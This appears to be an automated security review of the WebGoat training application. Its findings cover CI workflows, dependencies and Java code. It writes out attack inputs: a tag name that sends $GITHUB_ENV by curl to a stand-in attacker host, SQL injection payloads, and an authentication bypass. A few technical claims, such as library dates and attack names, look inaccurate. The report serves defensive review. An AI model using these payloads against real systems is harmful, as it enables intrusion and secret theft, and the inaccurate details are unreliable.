
## .github/workflows/build.yml

### [MEDIUM] CI actions referenced by mutable tag instead of immutable commit SHA
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Checkout git repository
                  uses: actions/checkout@v7
              -   name: Setup python
                  uses: actions/setup-python@v7
```
- **Explanation**: All third-party and first-party-external actions are pinned to mutable Git tags/refs (`@v7`, `@v3.0.1`, `@v1.2.0`, and notably `@v7` of `actions/checkout`/`actions/setup-python`, which are not published upstream tags). Tags can be moved by anyone who gains control of (or typosquats/compromises) the upstream repository, and unresolvable/hijacked refs can be silently re-pointed to attacker-controlled code. Because this workflow executes a full Maven build (`mvn verify`) that runs arbitrary plugin code from the repository, any tampered action runs in the same job with network access, the workspace contents and the automatically-injected `GITHUB_TOKEN`, enabling credential/token theft, repository modification and build-artifact poisoning of every build on `main` and on every pull request. Pin actions to full commit SHAs (with a comment naming the version) or vendor them.

### [LOW] Workflow does not restrict the GITHUB_TOKEN permissions
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732
- **Evidence**:
```
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: Neither the workflow nor any job declares a `permissions:` block, so every job inherits the repository-wide default `GITHUB_TOKEN` scope (commonly read/write for contents, pull-requests, checks, packages). The jobs execute untrusted repository content — pre-commit hooks (`pre-commit/action`, `pre-commit-ci/lite-action`) and arbitrary Maven build/plugin code from fork pull requests (`pull_request` trigger). Any malicious hook or Maven plugin therefore runs with a repo-scoped token whose scope is undefined here, allowing it to push changes, comment/close PRs, publish packages or read CI state far beyond what a build job needs. Add an explicit least-privilege block (e.g. top-level `permissions: contents: read` with `pull-requests: write` only where required).

## .github/workflows/release.yml

## Security Review — `.github/workflows/release.yml`

### [HIGH] Remote script injection via `${{ github.ref_name }}` interpolated into `run` block
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78 (also CWE-94 / CWE-707 — expression injection into shell)
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is taken verbatim from the pushed tag and substituted into the shell script *before* bash parses it. Git ref names permit `"`, `;`, `&`, `|`, `$`, backticks and `(` `)` (only spaces, `~ ^ : ? * [ \`, control chars and `..` are forbidden), so a tag such as

  `v1";curl -s -X POST --data-binary "$GITHUB_ENV" https://attacker.tld;#`

  breaks out of the quoted string and executes arbitrary commands on the runner. The same tainted value is propagated as `WEBGOAT_TAG_VERSION` / `WEBGOAT_MAVEN_VERSION` and re-expanded into later `run` blocks (line 30: `mvn ... -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`), giving a second injection point. Impact: the injected code runs with the job's `GITHUB_TOKEN` (`contents: write`) and can (a) exfiltrate the token and repo contents, (b) publish malicious release assets, and (c) — most severely — tamper with `$GITHUB_ENV`/`$GITHUB_PATH` or the working tree (`pom.xml`, `Dockerfile`, sources) *before* `mvn install` and the Docker build, baking backdoored artifacts into the signed-off release JAR and the `webgoat/webgoat:latest` image pushed to Docker Hub. The fix is to pass the value through `env:` (e.g. `env: { REF_NAME: ${{ github.ref_name }} }` and use `"$REF_NAME"`), never through `${{ }}` inside `run`.

### [MEDIUM] Third-party actions referenced by mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```
        - uses: actions/checkout@v7
...
          uses: softprops/action-gh-release@v3
...
          uses: devops-infra/action-commit-push@v1.5.0
...
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These actions are referenced by branch-like/mutable refs (`@v7`, `@v3`, `@v1.5.0`) rather than an immutable full commit SHA. Anyone who compromises (or socially engineers) an upstream maintainer account can move the tag/branch to a malicious commit; that code then executes in this workflow with `GITHUB_TOKEN` (`contents: write`, `pull-requests: write`) and with `secrets.DOCKERHUB_TOKEN` in scope for the login/build steps, allowing silent code tampering and artifact/image poisoning on every release. Pin all `uses:` entries to full commit SHAs (e.g. with Dependabot/Renovate `github-actions` updates) or use a controlled internal mirror.

### [LOW] Docker release artifacts published before the draft-release review gate
- **File**: `.github/workflows/release.yml:65`
- **CWE**: CWE-841 (Improper Enforcement of Behavioral Workflow)
- **Evidence**:
```
          push: true
          platforms: linux/amd64, linux/arm64
          tags: |
            webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}
            webgoat/webgoat:latest
```
- **Explanation**: The workflow deliberately creates the GitHub release as a *draft* so a human can review it (line 39), but the Docker images are pushed to Docker Hub immediately and unconditionally in the same run, and `latest` is overwritten for *any* `v*` tag (including a pre-release, re-pushed or previously published tag). The review control therefore does not protect the artifact most consumers pull, and version tags on Docker Hub remain mutable, so a re-pushed tag silently replaces the image users already deployed. Gate the push on a manual `environment` approval / non-draft release, use immutable digests or signatures (e.g. cosign attestations) for the published images.

## Dockerfile

### [LOW] Unpinned, mutable base image tag (supply-chain risk)
- **File**: `Dockerfile:2`
- **CWE**: CWE-829
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced only by a moving tag (`25-jdk-noble`) with no content digest (`@sha256:...`) and no reproducible pin. Anyone who gains write access to the upstream registry, a compromised/mirror tag, or a floating-tag refresh silently changes the entire runtime (JVM, glibc, CA bundle) of the deployed image without any change to this Dockerfile. Combined with the fact that the image is built and shipped as a pre-baked artifact (`target/webgoat-*.jar`), a poisoned base image runs with the application's privileges and full network access to `0.0.0.0:8080/9090`. Pinning by digest (and ideally using a JRE-only or distroless variant) removes this trust dependency.

### [LOW] JVM strong encapsulation disabled via broad `--add-opens`
- **File**: `Dockerfile:25`
- **CWE**: CWE-693
- **Evidence**:
```
    "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: These flags grant `ALL-UNNAMED` code deep reflection access into core JDK internals (`java.lang`, `java.io`, `sun.nio.ch`, `java.lang.reflect`). Classpath libraries that are not module-aware — including any third-party JAR bundled in `webgoat.jar` — can now use reflection to reach internal JDK types. This removes the JVM strong-encapsulation mitigation that blocks many reflection-based exploitation gadgets and deserialization chains (e.g., manipulating `Field`/`Method` objects of internal classes to achieve RCE from a single deserialization or expression-injection bug), converting otherwise limited bugs into full remote code execution. The scope should be narrowed to the exact packages the application requires (or the flags removed for production builds). Note also that the same list is duplicated (lines 26/33, 31/34, 32/35), which is a sign the set is copied rather than reviewed for minimum necessity.

## pom.xml

### [CRITICAL] XStream 1.4.5 on the classpath — unpatched deserialization RCE gadgets

- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
      <xstream.version>1.4.5</xstream.version>
```
and the actual runtime dependency (`pom.xml:145` / `pom.xml:333`):
```
        <dependency>
          <groupId>com.thoughtworks.xstream</groupId>
          <artifactId>xstream</artifactId>
          <version>${xstream.version}</version>
        </dependency>
```
```
      <dependency>
        <groupId>com.thoughtworks.xstream</groupId>
        <artifactId>xstream</artifactId>
      </dependency>
```
- **Explanation**: XStream 1.4.5 (2017) predates the XStream security framework (introduced in 1.4.18 with default-deny converters) and is therefore affected by the long list of arbitrary-code-execution converter gadgets published after it (CVE-2020-26217 `dynamic-proxy`/`SortedMap` chains, CVE-2021-21344 … CVE-2021-21351, CVE-2021-29505, CVE-2021-39139 … CVE-2021-43859, etc.). Any endpoint that hands attacker-controlled XML to `XStream.fromXML()` (the `xmlinjection`/`XStream` lessons use it directly) allows remote unauthenticated code execution in the server JVM, plus full read of local files and credentials. Because this is a compile-scope dependency of the main artifact, the gadget-laden library ships in the production jar rather than only in test scope. Upgrade to a current XStream (≥ 1.4.21) and register an explicit `XStream.setupDefaultSecurity()` allow-list.

### [MEDIUM] End-of-life JWT library jjwt 0.9.1 used for authentication tokens

- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
      <jjwt.version>0.9.1</jjwt.version>
```
```
        <dependency>
          <groupId>io.jsonwebtoken</groupId>
          <artifactId>jjwt</artifactId>
          <version>${jjwt.version}</version>
        </dependency>
```
- **Explanation**: `io.jsonwebtoken:jjwt:0.9.1` (2017) is the legacy pre-0.10 API that is unmaintained and pulled in for token signing/verification in the JWT lessons. It lacks the modern, safe-by-default parser of 0.10+/0.12 (explicit algorithm set, mandatory key/alg binding, strict `none` rejection, `Jwts.parser().verifyWith(...)`), and its `signWith(alg, String)` / Base64 handling relies on `javax.xml.bind.DatatypeConverter` (hence the extra `jaxb-api` dependency at `pom.xml:254`). Code written against this API routinely ends up accepting algorithm confusion (`HS256` vs `RS256`) or tokens with an empty/`none` signature, letting an attacker forge an administrative JWT. Migrate to `jjwt-api`/`jjwt-jackson`/`jjwt-impl` 0.12.x with an explicit allowed-algorithm and key configuration.

### [MEDIUM] Test-only WireMock server bundled into the production artifact (compile scope)

- **File**: `pom.xml:433`
- **CWE**: CWE-1104
- **Evidence**:
```
      <dependency>
        <groupId>org.wiremock</groupId>
        <artifactId>wiremock-standalone</artifactId>
      </dependency>
```
(plus the managed entry at `pom.xml:211`, which also carries no `<scope>test</scope>`)
- **Explanation**: Every other test library in this POM is explicitly scoped `test` (`rest-assured`, `playwright`, the test starters), but `wiremock-standalone` is declared in the main `<dependencies>` block with default `compile` scope, so it is packaged into `webgoat-<version>.jar`. `wiremock-standalone` is a self-contained mock HTTP server that shades a full Jetty servlet container, BouncyCastle, Jing and a JSON/XML parser tree. Shipping it means the deployable carries an unused embedded HTTP server, a large and constantly-changing third-party code base, and additional CVE surface for the runtime — every one of those transitive components is now in the production trust boundary even though no lesson uses it. Move the dependency into `<scope>test</scope>` (or into the `dependencyManagement` entry) so it is stripped from the repackaged boot jar.

### [LOW] Development-only Spring Boot migrator tool enabled at runtime scope

- **File**: `pom.xml:448`
- **CWE**: CWE-16
- **Evidence**:
```
      <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-properties-migrator</artifactId>
        <scope>runtime</scope>
      </dependency>
```
- **Explanation**: `spring-boot-properties-migrator` is a build/upgrade aid that hooks the `Environment` at startup, walks all configuration properties and logs migration hints. It is documented as something to remove before shipping. Keeping it at `runtime` scope in the deployed artifact adds startup-time reflection over the whole property set and writes its diagnostics to the application log — in a multi-user web app those logs are frequently exposed (WebGoat itself exposes log output to the trainee UI), so internal configuration names/values (data-source URLs, OAuth client registrations configured via `spring-boot-starter-oauth2-client`) can leak. Restrict it to `<scope>provided</scope>`/a local-only profile or delete it once the property migration is done.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  /**
   * Execute a task when de-serializing a saved or received object.
   */
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
```
- **Explanation**: `VulnerableTaskHolder` is `Serializable` and defines a `readObject` custom deserialization callback that immediately performs side effects using the deserialized field values. Any attacker who can influence bytes that reach an `ObjectInputStream` (HTTP request body/cookie, JMX/RMI endpoint, session persistence file, cache, queue message, or any endpoint that accepts a serialized `VulnerableTaskHolder`) can craft a gadget object whose `taskAction` is executed at deserialization time — before any application-level validation can occur. Because the class is a simple POJO with a stable `serialVersionUID = 2`, building the malicious payload is trivial (e.g. with `ysoserial`-style tooling or hand-rolled serialization streams). This gives unauthenticated remote code execution in the JVM's security context, allowing data theft, tampering with the stored tasks, and full host compromise. No allow/deny-list or `ObjectInputFilter` is applied to the stream.

### [CRITICAL] OS Command Injection via Deserialized `taskAction`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```
    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `taskAction` string read out of the serialized stream is passed straight to `Runtime.getRuntime().exec()`. The guard only checks the first five/six characters and the total length, so an attacker fully controls the executed command line (e.g. `ping -c 1 <host>` for outbound exfiltration/port scanning, or a `sleep`-prefixed payload that is leveraged through the available token stream). The spawned process inherits the server's privileges and its output is captured, giving the attacker a command-execution oracle. Even with the prefix restriction, this is arbitrary process spawning on the host: an attacker can launch any executable whose name begins with `ping`/`sleep` (including a planted or path-qualified binary reachable through `PATH`), causing DNS/HTTP egress, internal network pivoting, or denial of service. The command must never come from deserialized input; it should be constrained to a fixed allow-list of validated arguments with no user-controlled data, or replaced by a safe API call.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Cross-Site Request Forgery protection disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is turned off for the entire `SecurityFilterChain`, yet the application authenticates users with a session cookie (`formLogin` + `JSESSIONID` invalidation on logout) and exposes state-changing endpoints, including the admin API `/service/admin/**` and the unauthenticated `POST /mail` writer. An attacker can host a page that auto-submits a form/image/`fetch` to any of these endpoints while a victim is logged in; the browser attaches the session cookie automatically. If the victim holds `WEBGOAT_ADMIN`, an attacker can drive administrative operations (and any authenticated user can perform data-modifying requests) without the victim's knowledge. There is no `SameSite`/token mitigation elsewhere in this configuration, so all endpoints inherit the flaw.

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  @Primary
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: This bean is `@Primary`, so every component that injects a `PasswordEncoder` (registration, password change, admin user creation) compares and stores passwords in cleartext. Any read access to the backing store — a database dump, backup file, admin export, or the SQL-injection lesson's data — immediately yields usable credentials for every account, and users are extremely likely to reuse these passwords elsewhere, enabling credential-stuffing attacks against external services. It also makes offline cracking of a stolen store unnecessary.

### [HIGH] Spring Boot Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
                      "/plugins/**",
                      "/proxy.pac",
                      "/registration",
                      "/register.mvc",
                      "/actuator/**")
                  .permitAll()
```
- **Explanation**: The wildcard `/actuator/**` matcher makes every actuator endpoint anonymously reachable. Depending on the enabled endpoints this leaks internal configuration, environment properties and secrets (`/actuator/env`, `/actuator/configprops`), the full JVM heap including in-memory credentials, session ids and tokens (`/actuator/heapdump`), routing/mapping internals (`/actuator/mappings`, `/actuator/beans`), and — if write endpoints such as `/actuator/shutdown`, `/actuator/loggers`, or `/actuator/jolokia` are present — allows denial of service or runtime tampering by an unauthenticated remote attacker.

### [MEDIUM] Unauthenticated state-changing mailbox write endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```java
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The mailbox ingestion endpoint is made fully public with no authentication, signature, or shared-secret check (the comment confirms it is reachable for a session-less `RestTemplate` call). Anyone on the network can POST arbitrary mail content to `/mail` in a loop: this floods legitimate users' mailboxes (storage/resource exhaustion), and, because the message target/recipient is attacker-supplied, allows forging messages that appear to originate from the application itself — a reliable phishing channel rendered over a trusted origin. Since the mailbox is subsequently rendered in the web UI, forged content also becomes a stored-XSS/defacement vector if the mail body is not encoded by the viewer.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers DSL removes `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options: nosniff`, `Cache-Control`/`Pragma`, `HSTS` and `Content-Security-Policy` from every response. With framing permitted, an attacker can embed the login form or the authenticated admin pages in a transparent iframe on their own site and overlay it to capture credentials or perform click-jacking (e.g. forcing clicks on `/service/admin/**` actions). The missing `nosniff` and CSP also widen the impact of any reflected/stored XSS elsewhere in the app, and missing HSTS permits SSL-stripping downgrade of the session cookie.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken Access Control – `DELETE /mail` wipes every user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The handler takes no `Authentication` and performs an unscoped `deleteAll()` on the shared `MailboxRepository`, which stores mail for **all** users (see the recipient-scoped queries in `mail()` and `count()`). Any authenticated user (and, depending on the security config, potentially any caller able to reach `/mail`) can issue a single `DELETE /mail` request and permanently destroy the entire mailbox store — including other users' lesson mails, challenge hints/credentials and any state a lesson depends on. This is both a missing authorization check and an irrecoverable cross-tenant data-loss/DoS primitive. The operation should be filtered by the authenticated recipient (e.g. `deleteByRecipient(username)`).

### [MEDIUM] Unauthenticated email spoofing – arbitrary sender/recipient accepted by `POST /mail`
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-345
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The whole `Email` entity is bound straight from the request body. The caller controls `sender`, `recipient`, `subject` and `content`; only `time` is forced server-side. There is no check that the sender matches the authenticated principal and no restriction on the recipient, so any client can inject messages that appear to come from another user, from a lesson, or from the application itself into **any** user's mailbox. Because the mailbox is the channel through which WebGoat lessons deliver instructions/links to the victim, this enables in-application phishing (fake "here is your secret link" mail), spoofed lesson state, and pollution of another user's mailbox. The sender should be derived from `Authentication` and the recipient validated/limited.

### [LOW] Shared "anonymous" mailbox leaks mail across unauthenticated visitors
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-284
- **Evidence**:
```java
    String username = (null != authentication) ? authentication.getName() : "anonymous";
    ModelAndView modelAndView = new ModelAndView();
    List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When no authentication is present the controller silently falls back to the literal recipient `"anonymous"`, which is not a per-session identity. Every unauthenticated visitor therefore reads the *same* mailbox (`GET /mail` and `GET /mail/count` both resolve to `"anonymous"`), and one visitor opening the mailbox marks everyone's messages as read. Any mail previously addressed to `anonymous` (or addressed there by the spoofing endpoint above) is disclosed to all anonymous callers — cross-identity data disclosure. The endpoint should reject unauthenticated requests instead of collapsing them into a single shared account.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL injection via username in `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
  private void createLessonsForUser(WebGoatUser webGoatUser) {
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
    flywayLessons.apply(webGoatUser.getUsername()).migrate();
  }
```
- **Explanation**: The username supplied at account creation is concatenated directly into a DDL statement executed through `JdbcTemplate.execute()`. Wrapping the value in double quotes is not an escape: PostgreSQL/H2 only treat a `"` as part of a quoted identifier when it is not present in the value, so a username containing a quote breaks out of the identifier context. For example a registration with the username `x" authorization dba; CREATE TABLE pwned AS SELECT * FROM webgoat_users; --` (or any statement-terminating payload) terminates the `CREATE SCHEMA` and lets the attacker run arbitrary SQL with the privileges of the application's DB account (which is the `dba`/superuser-ish account, given `authorization dba`). This yields full read/write access to every schema and table (all users' credentials, progress, mailbox contents) and the ability to modify or drop data. The same value is also passed to `flywayLessons.apply(...)`, so the injected identifier is used for a second, Flyway-controlled code path.

### [HIGH] Unverified password change – `resetPassword` requires no authentication, token, or old password
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94`
- **CWE**: CWE-620
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The service exposes an account-password reset primitive that performs no identity proof whatsoever: no current-password check, no one-time/reset token, no e-mail confirmation step, and no check that the caller is allowed to modify that account (the caller's identity is never even referenced). Any actor who can reach the code path that invokes this method (e.g. a "forgot password"/profile endpoint reachable from the web UI) can change the password of an arbitrary account — including administrators — simply by supplying the victim's user name, resulting in immediate full account takeover. Combined with `getAllUsers()`/`loadUserByUsername` enumeration this is directly exploitable.

### [MEDIUM] Passwords stored in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
```
```java
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: User credentials are persisted verbatim, without any key derivation or salted hash (`new WebGoatUser(username, password)` in `addUser` and the reset path above). The password column in the `webgoat_users` table therefore contains recoverable secrets in the clear. Anyone who obtains read access to the database — through the SQL injection above, a backup/snapshot leak, or an SQL-injection-style read in any lesson — immediately gets every user's password and can reuse it on other systems, since no hashing protects the values even offline.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [CRITICAL] Authentication bypass in security-question verification (ignored `userId`, keys not enforced)
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The method returns `true` for any submission whose map size happens to equal the number of stored questions (2), as long as the two required keys are *absent* or their values match. Every real check is guarded by `containsKey(...)`, so the verification is only performed when the attacker chooses to include those keys. An attacker therefore bypasses account verification by posting two arbitrary key/value pairs, e.g. `secQuestionX=a&secQuestionY=b` (or `foo=1&bar=2`). Additionally, the `userId` parameter is completely ignored — the answers are always compared against the hardcoded `verifyUserId` (1223445) record — so a caller that relies on this to verify an arbitrary user can be tricked into authenticating as that fixed identity. This grants full account takeover / verification bypass without knowing any secret answer.

### [HIGH] Hardcoded authentication secrets (security answers) in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:18`
- **CWE**: CWE-798
- **Evidence**:
```java
  static {
    userSecQuestions.put("secQuestion0", "Dr. Watson");
    userSecQuestions.put("secQuestion1", "Baker Street");
  }
```
- **Explanation**: The "security credentials" used by `verifyAccount` are hardcoded plaintext constants in the source (and thus in the compiled artifact). Anyone with read access to the repository, the JAR/war, or a decompiler learns the exact values required to pass the account-verification step (`secQuestion0=Dr. Watson`, `secQuestion1=Baker Street`), defeating the second factor for every deployment. There is also no per-user salt/rotation, so one leaked answer authenticates everywhere.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection in Login Query (string concatenation into SQL)
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
    ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The query is built by concatenating the raw `username_login` and `password_login` request parameters directly into the SQL string before it is handed to `prepareStatement`, so a `PreparedStatement` is used but never actually parameterized. An attacker fully controls the `password_login` value and can break out of the quoted literal, e.g. `password_login=' or '1'='1` (or `' or 1=1 --`) yields `... and password = '' or '1'='1'`, which returns a row from `challenge_users` for the `Larry` account. Because the code only checks `resultSet.next()`, the authentication check is bypassed and the endpoint returns `success(...)` including the lesson flag (`flags.getFlag(5)`), leaking the challenge secret. The same primitive can be used for blind/boolean-based extraction of other data in the lesson database, and, depending on the DB user's privileges, for stacked statements or data modification. Fix: use bound parameters, e.g. `connection.prepareStatement("select password from challenge_users where userid = ? and password = ?")` with `setString(1, ...)`, and compare the password hash rather than a plaintext literal.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent selection (e may be 3 or 5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326 (Inadequate Encryption Strength) — also related to CWE-327
- **Evidence**:
```java
    private static final BigInteger[] FERMAT_PRIMES = {
      BigInteger.valueOf(3),
      BigInteger.valueOf(5),
      BigInteger.valueOf(17),
      BigInteger.valueOf(257),
      BigInteger.valueOf(65537)
    };
...
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
    keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: The key-generation helper does not fix the RSA public exponent; it picks one at random from `{3, 5, 17, 257, 65537}`. Two of the five choices (3 and 5) are far below the exponent floor recommended by NIST SP 800-57 / RFC 8017 (§3.4: `e` should be ≥ 65537, and small exponents are explicitly discouraged). Keys generated here are then used by this class for `SHA256withRSA` signing and for the modulus/signature assignment check. Small exponents materially weaken the scheme:
  - `e = 3` makes RSA vulnerable to Håstad-style low-exponent broadcast and Franklyn–Reeson related-message attacks when the same (or related) messages are signed/encrypted under several keys — which is exactly what happens when this method is called repeatedly for different users/sessions.
  - Short exponents also shrink the Coppersmith-style low-public-exponent attack surface and, combined with any padding oracle or partially controlled message, allow recovering the message/signature without the private key.
  - It also breaks interop/verification assumptions of consumers that expect a standard exponent.

  The fix is to use the fixed, standard exponent (65537) or let the JCA provider choose it, e.g. `keyPairGenerator.initialize(2048)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Predictable PRNG (`java.util.Random`) used to pick the secret value
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```java
      String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a 48‑bit LCG that is fully recoverable from a handful of observed outputs. Here it is the only source of entropy deciding the "secret" whose hash is handed to the user and whose value must be reproduced to pass the exercise. An attacker who can observe a few session outputs (or who simply observes the returned hash and matches it against the deterministic MD5/SHA‑256 of the candidate secrets) can reconstruct the generator state and predict which value will be issued for subsequent sessions. Any secret/token derived from a `Random()`-based choice must use `SecureRandom`; as written the selection is not unpredictable.

### [MEDIUM] Broken hash algorithm: MD5 used to protect a secret value
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
        MessageDigest md = MessageDigest.getInstance("MD5");
        md.update(secret.getBytes());
        byte[] digest = md.digest();
        md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint exposes an unsalted MD5 digest of a secret (lines 39‑46 and the shared helper `getHash` at line 83). MD5 is cryptographically broken (practical collision attacks, CWE‑328) and, being a single fast round with no salt and no work factor, an attacker who obtains a digest (or a collision‑preimage for equality checks) can recover the underlying secret by brute force/dictionary attack in milliseconds — the `SECRETS` dictionary is only 5 entries, so the digest is reversed instantly. Any place where this pattern is reused for credential or token protection allows full secret recovery. Use a salted, slow KDF (bcrypt/scrypt/Argon2id) or at minimum SHA‑256 with a per‑value random salt.

### [LOW] Hard-coded credential/secret list embedded in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
